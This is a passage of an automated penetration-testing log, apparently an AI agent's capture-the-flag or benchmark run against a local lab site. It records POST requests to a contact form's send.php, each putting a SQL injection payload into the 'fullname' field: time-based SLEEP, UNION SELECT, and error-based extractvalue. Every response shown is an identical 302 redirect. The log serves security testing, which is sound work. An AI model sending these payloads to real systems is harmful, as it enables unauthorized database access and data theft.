POST /send.php HTTP/1.1
Host: 127.0.0.1:33084
Content-Type: application/x-www-form-urlencoded
Connection: close
Content-Length: 64

message=9&email=e&phone=1&subject=s&fullname=x' AND SLEEP(3)-- -
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/temp/http-response-317765085.txt
Response (truncated):
HTTP/1.1 302 Found
Date: Sat, 12 Dec 2026 05:03:06 GMT
Server: Apache/2.4.59 (Debian)
X-Powered-By: PHP/8.3.6
Location: index.html
Connection: close
Content-Type: text/html; charset=UTF-8
Content-Length: 18555



<!DOCTYPE html>
<html lang="en">

<head>
   <meta charset="UTF-8" />
   <meta http-equiv="X-UA-Compatible" content="IE=edge" />
   <meta name="viewport" content="width=device-width, initial-scale=1.0" />
   <title>Contact US</title>
   <link rel="icon" href="favicon.ico">
   <link href="style.css" rel="stylesheet">
</head>

<body x-data="{ page: '404', 'darkMode': true, 'stickyMenu': false, 'navigationOpen': false, 'scrollTop': false }" x-init="
         darkMode = JSON.parse(localStorage.getItem('darkMode'));
         $watch('darkMode', value => localStorage.setItem('darkMode', JSON.stringify(value)))" :class="{'b eh': darkMode === true}">

   <header class="g s r vd ya cj" :class="{ 'hh sm _k dj bl ll' : stickyMenu }" @scroll.window="stickyMenu = (window.pageYOffset > 20) ? true : false">
      <div class="bb ze ki xn 2xl:ud-px-0 oo wf yf i">
         <div class="vd to/4 tc wf yf">
            <a href="index.html">
               <img class="om" src="images/logo

--- Request #8 ---
URL: http://127.0.0.1:33084/send.php
Path: /send.php
HTTPS: false
Status: 302
Size: 18568 bytes
Duration: 7ms
request #8 packet (preview):
POST /send.php HTTP/1.1
Host: 127.0.0.1:33084
Content-Type: application/x-www-form-urlencoded
Connection: close
Content-Length: 72

message=9&email=e&phone=1&subject=s&fullname=x' UNION SELECT 1,2,3,4-- -
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/temp/http-response-2788195494.txt
Response (truncated):
HTTP/1.1 302 Found
Date: Sat, 12 Dec 2026 05:03:06 GMT
Server: Apache/2.4.59 (Debian)
X-Powered-By: PHP/8.3.6
Location: index.html
Connection: close
Content-Type: text/html; charset=UTF-8
Content-Length: 18555



<!DOCTYPE html>
<html lang="en">

<head>
   <meta charset="UTF-8" />
   <meta http-equiv="X-UA-Compatible" content="IE=edge" />
   <meta name="viewport" content="width=device-width, initial-scale=1.0" />
   <title>Contact US</title>
   <link rel="icon" href="favicon.ico">
   <link href="style.css" rel="stylesheet">
</head>

<body x-data="{ page: '404', 'darkMode': true, 'stickyMenu': false, 'navigationOpen': false, 'scrollTop': false }" x-init="
         darkMode = JSON.parse(localStorage.getItem('darkMode'));
         $watch('darkMode', value => localStorage.setItem('darkMode', JSON.stringify(value)))" :class="{'b eh': darkMode === true}">

   <header class="g s r vd ya cj" :class="{ 'hh sm _k dj bl ll' : stickyMenu }" @scroll.window="stickyMenu = (window.pageYOffset > 20) ? true : false">
      <div class="bb ze ki xn 2xl:ud-px-0 oo wf yf i">
         <div class="vd to/4 tc wf yf">
            <a href="index.html">
               <img class="om" src="images/logo

--- Request #9 ---
URL: http://127.0.0.1:33084/send.php
Path: /send.php
HTTPS: false
Status: 302
Size: 18568 bytes
Duration: 5ms
request #9 packet (preview):
POST /send.php HTTP/1.1
Host: 127.0.0.1:33084
Content-Type: application/x-www-form-urlencoded
Connection: close
Content-Length: 94

message=9&email=e&phone=1&subject=s&fullname=x' AND extractvalue(1,concat(0x7e,version()))-- -
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/temp/http-response-3308838313.txt
Response (truncated):
HTTP/1.1 302 Found
Date: Sat, 12 Dec 2026 05:03:06 GMT
Server: Apache/2.4.59 (Debian)
X-Powered-By: PHP/8.3.6
Location: index.html
Connection: close
Content-Type: text/html; charset=UTF-8
Content-Length: 18555



<!DOCTYPE html>
<html lang="en">

<head>
   <meta charset="UTF-8" />
   <meta http-equiv="X-UA-Compatible" content="IE=edge" />
   <meta name="viewport" content="width=device-width, initial-scale=1.0" />
   <title>Contact US</title>
   <link rel="icon" href="favicon.ico">
   <link href="style.css" rel="stylesheet">
</head>

<body x-data="{ page: '404', 'darkMode': true, 'stickyMenu': false, 'navigationOpen': false, 'scrollTop': false }" x-init="
         darkMode = JSON.parse(localStorage.getItem('darkMode'));
         $watch('darkMode', value => localStorage.setItem('darkMode', JSON.stringify(value)))" :class="{'b eh': darkMode === true}">

   <header class="g s r vd ya cj" :class="{ 'hh sm _k dj bl ll' : stickyMenu }" @scroll.window="stickyMenu = (window.pageYOffset > 20) ? true : false">
      <div class="bb ze ki xn 2xl:ud-px-0 oo wf yf i">
         <div class="vd to/4 tc wf yf">
            <a href="index.html">
               <img class="om" src="images/logo

--- Request #10 ---
URL: http://127.0.0.1:33084/send.php
Path: /send.php
HTTPS: false
Status: 302
Size: 18568 bytes
Duration: 13ms
request #10 packet (preview):
POST /send.php HTTP/1.1
Host: 127.0.0.1:33084
Content-Type: application/x-www-form-urlencoded
Connection: close
Content-Length: 64

message=9&email=e&phone=1&subject=s&fullname=x) AND SLEEP(3)-- -
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/temp/http-response-1397204270.txt
Response (truncated):
HTTP/1.1 302 Found
Date: Sat, 12 Dec 2026 05:03:06 GMT
Server: Apache/2.4.59 (Debian)
X-Powered-By: PHP/8.3.6
Location: index.html
Connection: close
Content-Type: text/html; charset=UTF-8
Content-Length: 18555



<!DOCTYPE html>
<html lang="en">

<head>
   <meta charset="UTF-8" />
   <meta http-equiv="X-UA-Compatible" content="IE=edge" />
   <meta name="viewport" content="width=device-width, initial-scale=1.0" />
   <title>Contact US</title>
   <link rel="icon" href="favicon.ico">
   <link href="style.css" rel="stylesheet">
</head>

<body x-data="{ page: '404', 'darkMode': true, 'stickyMenu': false, 'navigationOpen': false, 'scrollTop': false }" x-init="
         darkMode = JSON.parse(localStorage.getItem('darkMode'));
         $watch('darkMode', value => localStorage.setItem('darkMode', JSON.stringify(value)))" :class="{'b eh': darkMode === true}">

   <header class="g s r vd ya cj" :class="{ 'hh sm _k dj bl ll' : stickyMenu }" @scroll.window="stickyMenu = (window.pageYOffset > 20) ? true : false">
      <div class="bb ze ki xn 2xl:ud-px-0 oo wf yf i">
         <div class="vd to/4 tc wf yf">
            <a href="index.html">
               <img class="om" src="images/logo

--- Request #11 ---
URL: http://127.0.0.1:33084/send.php
Path: /send.php
HTTPS: false
Status: 302
Size: 18568 bytes
Duration: 6ms
request #11 packet (preview):
POST /send.php HTTP/1.1
Host: 127.0.0.1:33084
Content-Type: application/x-www-form-urlencoded
Connection: close
Content-Length: 69

message=9&email=e&phone=1&subject=s&fullname=x'||(SELECT SLEEP(3))||'
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/temp/http-response-1772012891.txt
Response (truncated):
HTTP/1.1 302 Found
Date: Sat, 12 Dec 2026 05:03:06 GMT
Server: Apache/2.4.59 (Debian)
X-Powered-By: PHP/8.3.6
Location: index.html
Connection: close
Content-Type: text/html; charset=UTF-8
Content-Length: 18555



<!DOCTYPE html>
<html lang="en">

<head>
   <meta charset="UTF-8" />
   <meta http-equiv="X-UA-Compatible" content="IE=edge" />
   <meta name="viewport" content="width=device-width, initial-scale=1.0" />
   <title>Contact US</title>
   <link rel="icon" href="favicon.ico">
   <link href="style.css" rel="stylesheet">
</head>

<body x-data="{ page: '404', 'darkMode': true, 'stickyMenu': false, 'navigationOpen': false, 'scrollTop': false }" x-init="
         darkMode = JSON.parse(localStorage.getItem('darkMode'));
         $watch('darkMode', value => localStorage.setItem('darkMode', JSON.stringify(value)))" :class="{'b eh': darkMode === true}">

   <header class="g s r vd ya cj" :class="{ 'hh sm _k dj bl ll' : stickyMenu }" @scroll.window="stickyMenu = (window.pageYOffset > 20) ? true : false">
      <div class="bb ze ki xn 2xl:ud-px-0 oo wf yf i">
         <div class="vd to/4 tc wf yf">
            <a href="index.html">
               <img class="om" src="images/logo

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /send.php | 302 | 18568 | 6ms | 
2 | /send.php | 302 | 18568 | 5ms | 
3 | /send.php | 302 | 18568 | 6ms | 
4 | /send.php | 302 | 18568 | 11ms | 
5 | /send.php | 302 | 18568 | 11ms | 
6 | /send.php | 302 | 18568 | 6ms | 
7 | /send.php | 302 | 18568 | 6ms | 
8 | /send.php | 302 | 18568 | 7ms | 
9 | /send.php | 302 | 18568 | 5ms | 
10 | /send.php | 302 | 18568 | 13ms | 
11 | /send.php | 302 | 18568 | 6ms | 

[info] multi-packet summary: requests=11, sent=11, responses=11, filtered=0, errors=0, status=map[302:11]


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/aispace/1497_session_20261212_b3e6b/task_plan-taskb17afb5e-1748-4a50-a491-71d6cec0cc4b_注入利用枚举库表列并提取_flag/tool_calls/21_do_http_request_fullname_array_sqli/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/aispace/1497_session_20261212_b3e6b/task_plan-taskb17afb5e-1748-4a50-a491-71d6cec0cc4b_注入利用枚举库表列并提取_flag/tool_calls/21_do_http_request_fullname_array_sqli/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/aispace/1497_session_20261212_b3e6b/task_plan-taskb17afb5e-1748-4a50-a491-71d6cec0cc4b_注入利用枚举库表列并提取_flag/tool_calls/21_do_http_request_fullname_array_sqli/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/aispace/1497_session_20261212_b3e6b/task_plan-taskb17afb5e-1748-4a50-a491-71d6cec0cc4b_注入利用枚举库表列并提取_flag/tool_calls/21_do_http_request_fullname_array_sqli/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/aispace/1497_session_20261212_b3e6b/task_plan-taskb17afb5e-1748-4a50-a491-71d6cec0cc4b_注入利用枚举库表列并提取_flag/tool_calls/21_do_http_request_fullname_array_sqli/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/aispace/1497_session_20261212_b3e6b/task_plan-taskb17afb5e-1748-4a50-a491-71d6cec0cc4b_注入利用枚举库表列并提取_flag/tool_calls/21_do_http_request_fullname_array_sqli/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-125041_pid1454060/aispace/1497_session_20261212_b3e6b/task_plan-taskb17afb5e-1748-4a50-a491-71d6cec0cc4b_注入利用枚举库表列并提取_flag/tool_calls/21_do_http_request_fullname_array_sqli/manifest.json)
